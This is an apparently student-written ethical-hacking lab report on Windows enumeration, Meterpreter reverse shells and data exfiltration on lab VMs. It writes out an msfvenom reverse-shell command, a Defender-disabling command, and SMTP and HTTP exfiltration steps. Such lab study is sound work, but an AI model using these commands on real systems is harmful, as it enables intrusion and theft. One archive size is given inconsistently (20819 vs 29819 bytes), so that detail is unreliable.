Task 1 covers host enumeration using LOLBins, compression of output files using three different tools, and documentation of five additional enumeration commands beyond the twelve required.

Enumeration Output Files

I ran all enumeration commands as champuser on the win10-collin.clair VM, redirecting each command's output to a numbered text file in C:\temp. The output files are linked below via GitHub.

1_whoami.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/1_whoami.txt

2_tasklist.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/2_tasklist.txt

3_netstat.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/3_netstat.txt

4_services.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/4_services.txt

5_users.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/5_users.txt

6_groups.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/6_groups.txt

7_admins.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/7_admins.txt

8_ipconfig.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/8_ipconfig.txt

9_firewall.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/9_firewall.txt

10_arp.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/10_arp.txt

11_sessions.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/11_sessions.txt

12_systeminfo.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/12_systeminfo.txt

13_qwinsta.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/13_qwinsta.txt

14_patches.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/14_patches.txt

15_reg_services.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/15_reg_services.txt

16_schtasks.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/16_schtasks.txt

17_shares.txt: https://github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/17_shares.txt

Enumeration Script

I saved all commands to a single batch script at C:\temp\sysenum.bat so the full enumeration sequence can be re-run with one command.

sysenum.bat: github.com/CollinClair/sec335-Eth-Hack/blob/main/Lab3/enumeration/sysenum.bat

Note on net session: Command 11 returned no results on this machine because it is a standalone workgroup machine with no active inbound SMB connections. This is expected behavior. On a domain-joined file server this command would display every user currently accessing shared folders over SMB.

Five Additional LOLBin Commands

The first additional command is qwinsta. I ran it with no additional flags. It lists all active interactive and Remote Desktop sessions on the machine, showing the session name, the logged-in username, the session ID, and the current state. An attacker wants this information to know whether another user is currently active on the machine before doing something noisy like creating files, modifying the registry, or establishing a reverse shell. Triggering alerts while an admin is actively watching their screen is a significant operational risk.

The second is wmic qfe list. The qfe flag stands for Quick Fix Engineering, which is Microsoft's term for patches. This command outputs every installed Windows patch by KB number along with the date it was installed. An attacker cross-references this list against the National Vulnerability Database to identify which published CVEs have not been patched on this machine. This directly informs which exploits are likely to work without needing to run a noisy vulnerability scanner.

The third is reg query with the path HKLM\SYSTEM\CurrentControlSet\Services. This queries the Windows registry directly for every registered service, including ones that are currently stopped and therefore invisible to net start. An attacker reads the ImagePath value for each service to find ones that point to a file path that is writable by a low-privileged user. A writable service binary is a classic privilege escalation vector, which I demonstrated in Lab 1 with the RegSvc vulnerability.

The fourth is schtasks /query /fo LIST /v. The /query flag lists all scheduled tasks, /fo LIST formats the output as a readable list rather than a table, and /v enables verbose output which includes the account each task runs under and the full file path it executes. An attacker looks for tasks running as SYSTEM that reference a script or executable in a writable directory. Replacing that file gives code execution under SYSTEM the next time the task fires.

The fifth is net share. This lists all shared folders on the machine including hidden administrative shares like C$ and ADMIN$. An attacker maps these to understand where sensitive files might be accessible across the network without needing to browse the filesystem manually. It also reveals whether this machine is acting as a file server, which makes it a higher-value target for lateral movement.

Compression

I compressed all 17 enumeration output files using three different tools to compare their output formats and compression ratios.

For 7-Zip I downloaded the standalone 7zr.exe binary and ran it from C:\temp. It created archive_7z.7z at 20129 bytes. 7-Zip uses the LZMA compression algorithm which is slower than other methods but produces the smallest output.

<img width="505" height="282" alt="Screenshot 2026-09-19 105333" src="https://github.com/user-attachments/assets/9871dea8-53c6-47c6-bdef-84336b077524" />


For PowerShell I used the native Compress-Archive cmdlet which creates a standard .zip file using the .NET Deflate algorithm. It produced archive_ps.zip at 32050 bytes. PowerShell gave no output on success and returned silently to the prompt, which is normal behavior. I verified the file existed with ls.
Compress-Archive gives no terminal output on success so no screenshot is available, however the archive is confirmed to exist in the ls archive* comparison screenshot below.


For tar I used the native Windows tar.exe binary built into Windows 10. I used the -czvf flags where c creates a new archive, z compresses it with gzip, v prints each filename as it is added, and f specifies the output filename. It produced archive_tar.tar.gz at 20819 bytes and printed all 17 filenames to the terminal as it ran.

<img width="438" height="287" alt="Screenshot 2026-09-19 105530" src="https://github.com/user-attachments/assets/b1dd5ab4-b85b-4a4d-9e5b-4071055f9aef" />



The compression size comparison shows archive_7z.7z was smallest at 20129 bytes, archive_tar.tar.gz was close behind at 20819 bytes, and archive_ps.zip was largest at 32050 bytes. 7-Zip produced the best compression ratio because LZMA is a more aggressive algorithm than gzip or Deflate. PowerShell zip was the easiest to use because it is built into PowerShell with no download required and uses a simple cmdlet syntax.

<img width="1540" height="784" alt="preview" src="https://github.com/user-attachments/assets/217346c2-786c-49af-ba48-e69bb5421ca2" />


Task 2: Exfiltration via C2 Channel

Task 2 covers generating a Meterpreter reverse shell payload, establishing a session from the Windows VM back to Kali, and using that session to exfiltrate the compressed archives.

Part A: Reverse Shell Setup

I generated the Meterpreter payload on Kali using msfvenom with the following command, using port 8443 instead of the default 4444 as required:

msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.43 LPORT=8443 -f exe -o /home/champuser/shell.exe

This produced a 7680 byte Windows executable. I then started a listener in Metasploit using the multi/handler exploit with the matching payload, LHOST, and LPORT settings.

<img width="697" height="242" alt="Screenshot 2026-09-19 114809" src="https://github.com/user-attachments/assets/f3e158f6-ea0f-40a6-bac5-f100d3e0e38a" />


Before executing the payload I disabled Windows Defender real time monitoring using Set-MpPreference -DisableRealtimeMonitoring $true because Defender was quarantining the file on download. I then transferred shell.exe to the Windows VM using a PHP web server on Kali and Invoke-WebRequest on Windows, then executed it with Start-Process.

<img width="721" height="437" alt="Screenshot 2026-09-19 115752" src="https://github.com/user-attachments/assets/1c6f0994-8f2f-466d-9536-611a84e7e34f" />


The session opened successfully as shown above, with the connection going from 10.0.17.43:8443 to 10.0.17.64:54927.

Part B: File Exfiltration

With the Meterpreter session established I used the download command to transfer each archive from the Windows VM to Kali. Because Meterpreter's file system had trouble resolving paths under C:\temp, I first copied the archives to C:\Users\champuser using a shell command, then downloaded them using just the filename since Meterpreter's working directory was already C:\Users\champuser.


<img width="698" height="283" alt="Screenshot 2026-09-19 120431" src="https://github.com/user-attachments/assets/2019e4ea-ab73-4fb2-8156-2c704419f9dd" />

I then verified all three files arrived on Kali with correct sizes matching the originals using ls -la.

<img width="703" height="201" alt="Screenshot 2026-09-19 120504" src="https://github.com/user-attachments/assets/8c5c0c90-616f-46d8-b113-0be03d54b242" />


The sizes match exactly: archive_7z.7z at 20129 bytes, archive_ps.zip at 32050 bytes, and archive_tar.tar.gz at 29819 bytes.


Task 3: Archive Decompression and Verification

Task 3 covers decompressing each of the three archives on the Kali C2 server and verifying that the file contents match the originals from the Windows VM.

I created a separate destination folder for each archive to keep the extracted files organized, then decompressed all three using their respective tools.

For the 7z archive I used the 7z x command with the -o flag to specify the output directory. It extracted 17 files totaling 632830 bytes and reported "Everything is Ok."

For the zip archive I used unzip with the -d flag to specify the destination folder. It extracted all 17 files successfully.

For the tar archive I used tar with the -xzvf flags where x extracts, z decompresses with gzip, v prints each filename as it is extracted, and f specifies the input file. The -C flag directed output to the destination folder.

After each extraction I ran ls to confirm the files were present and cat on 1_whoami.txt to verify the contents were readable and matched the original output from the Windows VM.

A video showing each decompression command running, the extracted file listings, and one file opened and verified from each archive is linked below.

https://drive.google.com/file/d/1T3_W6PILd3PxXY15qW7Xb98OjXepv3Xw/view?usp=drive_link

Compression format answers

The smallest archive was archive_7z.7z at 20129 bytes, produced by 7-Zip using the LZMA algorithm. The easiest tool to use was PowerShell's Compress-Archive because it is built into PowerShell with no download required and uses a single cmdlet with simple syntax.

Task 4) Non-Standard Protocol Exfiltration

For Task 4 I exfiltrated data using two non-standard protocols: SMTP and HTTP. Both methods hide file transfer inside traffic that firewalls typically allow through without inspection.

For SMTP exfiltration I used Postfix running on Kali as a mail server and sent archive_ps.zip as an email attachment from the Windows VM using PowerShell's Send-MailMessage cmdlet addressed to [root@lab.test](mailto:root@lab.test) on port 25. On the Kali side I used munpack to extract the attachment directly from the mbox file at /var/mail/root. Note that the mailbox contained a prior test email at the start of the recording, which is visible briefly before the new message arrives. I then unzipped the recovered archive and confirmed one file was readable. SMTP is a useful exfiltration channel because mail traffic on port 25 is commonly allowed through firewalls and the file content is hidden inside the email body as base64.

https://drive.google.com/file/d/1RAoPLCp9zL8lNs2mJKWBYvdS2XDBhRVM/view?usp=drive_link

For HTTP exfiltration I ran a Python uploadserver on Kali on port 8888 and used curl.exe on the Windows VM to POST archive_ps.zip directly to the upload endpoint. Kali logged the incoming upload with a 204 response confirming successful receipt. I then unzipped the archive and opened one file to verify the contents were intact and readable. HTTP is effective for exfiltration because POST traffic blends in with normal web activity and is rarely blocked outright by firewalls.

https://drive.google.com/file/d/1cIszp2n07vSE3xWjHvJrEpQIagSW8JQy/view?usp=drive_link